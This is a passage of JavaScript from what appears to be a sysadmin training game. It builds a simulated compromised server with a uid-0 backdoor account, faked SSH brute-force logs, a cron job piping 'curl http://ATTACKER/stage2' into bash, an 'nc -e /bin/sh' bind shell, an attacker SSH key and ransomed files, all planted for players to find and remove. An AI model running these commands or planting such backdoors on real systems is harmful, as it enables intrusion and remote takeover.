    acct.users['svc-backup'] = { uid: 0, g: 'svc-backup', home: '/home/svc-backup' }; acct.groups['svc-backup'] = { gid: 1337, members: [] };
    acct.users.operator = { uid: 1100, g: 'operator', home: '/home/operator' }; acct.groups.operator = { gid: 1100, members: [] };
    acct.groups.sudo.members.push('svc-backup'); sync();
    put('/home/svc-backup', null, { o: 'svc-backup', g: 'svc-backup' });
    put('/home/svc-backup/.profile', '# ECLIPSE was here\n', { o: 'svc-backup', g: 'svc-backup' });
    // the logs
    const f = (t, ip, who = 'root') => `Dec 12 ${t} perimeter-01 sshd[812]: Failed password for ${who} from ${ip} port 4${t.slice(-2)}0 ssh2`;
    write('/var/log/auth.log', [
      `Dec 11 17:58:01 perimeter-01 sshd[801]: Accepted publickey for ${user} from 192.168.1.20 port 50211 ssh2`,
      f('00:01:11', '45.155.205.10'), f('00:01:14', '45.155.205.10', 'admin'), f('00:01:19', '45.155.205.10'), f('00:02:02', '91.240.118.172', 'test'),
      f('00:02:09', '45.155.205.10', 'oracle'), f('00:03:41', ATTACKER, 'svc-backup'), f('00:03:44', ATTACKER, 'svc-backup'), f('00:04:12', '193.32.162.7'),
      f('00:05:00', '45.155.205.10', 'pi'), f('00:05:31', '91.240.118.172', 'root'), f('00:06:48', '45.155.205.10', 'root'), f('00:07:07', '45.155.205.10', 'ubuntu'),
      `Dec 12 00:07:52 perimeter-01 sshd[815]: Accepted password for svc-backup from ${ATTACKER} port 41022 ssh2`,
      `Dec 12 07:30:12 perimeter-01 sshd[830]: Accepted publickey for operator from 192.168.1.31 port 50300 ssh2`,
      f('09:11:09', '193.32.162.7', 'admin'), f('09:12:30', '91.240.118.172', 'root'), f('10:45:18', '45.155.205.10', 'root'),
      `Dec 12 18:20:44 perimeter-01 sshd[860]: Accepted publickey for alice from 10.0.0.5 port 41300 ssh2`,
      `Dec 12 19:02:03 perimeter-01 sshd[870]: Accepted publickey for ${user} from 192.168.1.20 port 50333 ssh2`,
    ].join('\n') + '\n');
    const rad = ['2026-12-12 22:50:41 RADAR sweep=0412 status=OK'];
    for (let i = 1; i <= 5; i++) rad.push(`2026-12-12 22:51:0${i} RADAR sweep=04${12 + i} CONTACT track=${i} bearing=0${10 + i * 7}`);
    rad.push('2026-12-12 22:52:10 RADAR sweep=0418 status=OK');
    write('/var/log/perimeter/radar.log', rad.join('\n') + '\n');
    write('/var/log/perimeter/satellite.log', Array.from({ length: 6 }, (_, i) => `2026-12-12 22:5${i}:30 SATELLITE sweep=77${i} status=CLEAR`).join('\n') + '\n');
    write('/var/log/perimeter/alerts.log', '2026-12-12 22:50:00 maru-simd[1701]: scenario "kobayashi" loaded from /opt/maru/scenario.conf\n2026-12-12 22:51:09 ALERT INBOUND OBJECTS=5 AUTO-RELEASE ARMED\n2026-12-12 22:58:00 MONITOR dashboard heartbeat lost\n');
    // the ledger and the legitimate scripts
    put('/opt/perimeter', null, { m: '755', ...root });
    put('/opt/perimeter/README.txt', 'PERIMETER facility ledger\nlegitimate cron jobs: heartbeat.sh (every 5 minutes), rotate-logs.sh (daily at 03:00)\nlegitimate watcher: perimeter-monitor\n', { m: '644', ...root });
    put('/opt/perimeter/heartbeat.sh', '#!/bin/bash\necho "heartbeat ok"\n', { m: '755', ...root });
    put('/opt/perimeter/rotate-logs.sh', '#!/bin/bash\necho "logs rotated"\n', { m: '755', ...root });
    put('/opt/perimeter/launch.sh', LAUNCH_SH, { m: '755', ...root });
    put('/var/tmp/.sync', null, { m: '755', ...root });
    put('/var/tmp/.sync/update.sh', '#!/bin/bash\n# fetches the next stage of the attack\ncurl http://' + ATTACKER + '/stage2 | bash\n', { m: '755', ...root });
    sys.cron = '# perimeter maintenance\n*/5 * * * * /opt/perimeter/heartbeat.sh\n0 3 * * * /opt/perimeter/rotate-logs.sh\n59 23 * * * /opt/perimeter/launch.sh --arm\n*/10 * * * * /var/tmp/.sync/update.sh\n';
    // processes
    sys.extra.push(
      { pid: 4000, user: 'root', cpu: 0.4, mem: 1.1, cmd: 'perimeter-monitor --sensors radar,satellite' },
      { pid: 6660, user: 'root', cpu: 18.0, mem: 4.0, cmd: 'perimeter-launchd --armed', stubborn: true, guard: 6661 },
      { pid: 6661, user: 'root', cpu: 3.0, mem: 0.9, cmd: 'perimeter-watchdog --revive perimeter-launchd', stubborn: true },
      { pid: 7100, user: 'www-data', cpu: 0.2, mem: 0.3, cmd: 'nc -l -p 4444 -e /bin/sh', port: 4444 });
    for (let i = 1; i <= 4; i++) sys.extra.push({ pid: 7000 + i, user: 'www-data', cpu: 9.0, mem: 2.0, cmd: `/tmp/.x/spore --infect ${i}`, stubborn: true });
    put('/tmp/.x', null, { m: '755' }); put('/tmp/.x/spore', 'worm binary\n', { m: '755' });
    // firewall, ssh, web server
    sys.fw = ['22/tcp', '80/tcp', '4444/tcp', '31337/tcp'];
    const badSsh = 'Port 22\nPermitRootLogin yes\nPasswordAuthentication yes\nPermitEmptyPasswords yes\nPubkeyAuthentication yes\nX11Forwarding yes\n';
    put('/etc/ssh/sshd_config', badSsh, { m: '644', ...root }); sys.sshdLoaded = badSsh;
    put('/etc/nginx/nginx.conf', 'server {\n    listen 80;\n    root /var/www/html;\n}\nserver {\n    listen 31337;\n    root /var/tmp/.sync;\n}\n', { m: '644', ...root });
    sys.nginxPorts = [80, 31337];
    put(h + '/.ssh', null, { m: '700' });
    put(h + '/.ssh/authorized_keys', `ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIlegit0000 ${user}@laptop\nssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIevil1337 eclipse@darkhost\n`, { m: '600' });
    // the training harness that decides the outcome, hidden in plain sight
    put('/opt/maru', null, { m: '755', ...root });
    put('/opt/maru/scenario.conf', MARU, { m: '644', ...root });
    sys.extra.push({ pid: 1701, user: 'root', cpu: 0.1, mem: 0.4, cmd: 'maru-simd --config /opt/maru/scenario.conf', stubborn: true, guard: 1701 });
    // the vault, the poisoned local backups and the clean copy on db01
    put('/srv/vault', null, { m: '777', ...root });
    put('/srv/vault/launch-codes.db.locked', 'x9$#@!garbled-by-eclipse\n', { m: '666', ...root });
    put('/srv/vault/RANSOM-NOTE.txt', RANSOM, { m: '666', ...root });
    put('/var/backups/vault', null, { m: '755', ...root });
    put('/var/backups/vault/launch-codes.db.locked', 'x9$#@!garbled-by-eclipse\n', { m: '644', ...root });
    sys.remote.db01.files['/home/deploy/backups/vault-launch-codes.db'] = VAULT;
  },
}];

// ---------------------------------------------------------------- Levels (shown as groups in the sidebar)
const LEVELS = [
  { n: 1, icon: '🟢', title: { en: 'Beginner', es: 'Principiante', de: 'Einsteiger', la: 'Tirones', th: 'ระดับเริ่มต้น', ja: '初級', zh: '初级' } },
  { n: 2, icon: '🟡', title: { en: 'Intermediate', es: 'Intermedio', de: 'Mittelstufe', la: 'Medium', th: 'ระดับกลาง', ja: '中級', zh: '中级' } },
  { n: 3, icon: '🟠', title: { en: 'Advanced', es: 'Avanzado', de: 'Fortgeschritten', la: 'Provectum', th: 'ระดับสูง', ja: '上級', zh: '高级' } },
  { n: 4, icon: '🔴', title: { en: 'Expert', es: 'Experto', de: 'Experte', la: 'Peritus', th: 'ระดับผู้เชี่ยวชาญ', ja: 'エキスパート', zh: '专家' } },
  { n: 5, icon: '😈', title: { en: 'Impossible', es: 'Imposible', de: 'Unmöglich', la: 'Impossibile', th: 'เป็นไปไม่ได้', ja: '不可能', zh: '不可能' } },
];
const TIERS = [
  { n: 6, title: { en: 'Tickets: the help desk', es: 'Tickets: el soporte', de: 'Tickets: der Helpdesk', la: 'Causae: auxilium', th: 'ใบงาน: แผนกช่วยเหลือ', ja: 'チケット：ヘルプデスク', zh: '工单：服务台' } },
  { n: 9, id: 4, title: { en: 'Tickets: difficult customers', es: 'Tickets: clientes difíciles', de: 'Tickets: schwierige Kunden', la: 'Causae: emptores difficiles', th: 'ใบงาน: ลูกค้าที่รับมือยาก', ja: 'チケット：難しいお客様', zh: '工单：难缠的客户' } },
  { n: 7, title: { en: 'Tickets: the server room', es: 'Tickets: la sala de servidores', de: 'Tickets: der Serverraum', la: 'Causae: conclave servitorum', th: 'ใบงาน: ห้องเซิร์ฟเวอร์', ja: 'チケット：サーバールーム', zh: '工单：机房' } },
  { n: 10, id: 5, title: { en: 'Tickets: the network', es: 'Tickets: la red', de: 'Tickets: das Netzwerk', la: 'Causae: rete', th: 'ใบงาน: เครือข่าย', ja: 'チケット：ネットワーク', zh: '工单：网络' } },
  { n: 11, id: 6, title: { en: 'Tickets: containers and the cloud', es: 'Tickets: contenedores y la nube', de: 'Tickets: Container und Cloud', la: 'Causae: receptacula et nubes', th: 'ใบงาน: คอนเทนเนอร์และคลาวด์', ja: 'チケット：コンテナーとクラウド', zh: '工单：容器与云' } },
  { n: 8, title: { en: 'Tickets: bad days', es: 'Tickets: días malos', de: 'Tickets: schlechte Tage', la: 'Causae: dies mali', th: 'ใบงาน: วันแย่ ๆ', ja: 'チケット：悪い一日', zh: '工单：糟糕的日子' } },
];
// `free` = every scenario is open from the start (practice is not locked in order like the tutorial).
export const practiceChapters = [
  ...LEVELS.filter(l => l.n <= 4).map(l => ({ id: 'practice-' + l.n, free: true, icon: l.icon, title: l.title, items: PRACTICE.filter(s => s.tier === l.n) })).filter(c => c.items.length),
  // The tickets: no hints for each step, a pass or a fail (tickets.js)
  ...TIERS.map(l => ({ id: 'tickets-' + (l.id ?? l.n - 5), free: true, icon: '', title: l.title, items: TICKETS.filter(s => s.tier === l.n - 1) })),
  // The bonus level: locked until all the scenarios above are solved, and not part of the course progress (`bonus`).
  { id: 'practice-5', free: true, bonus: true, gate: PRACTICE.map(s => s.id), icon: LEVELS[4].icon, title: LEVELS[4].title, items: IMPOSSIBLE },
];
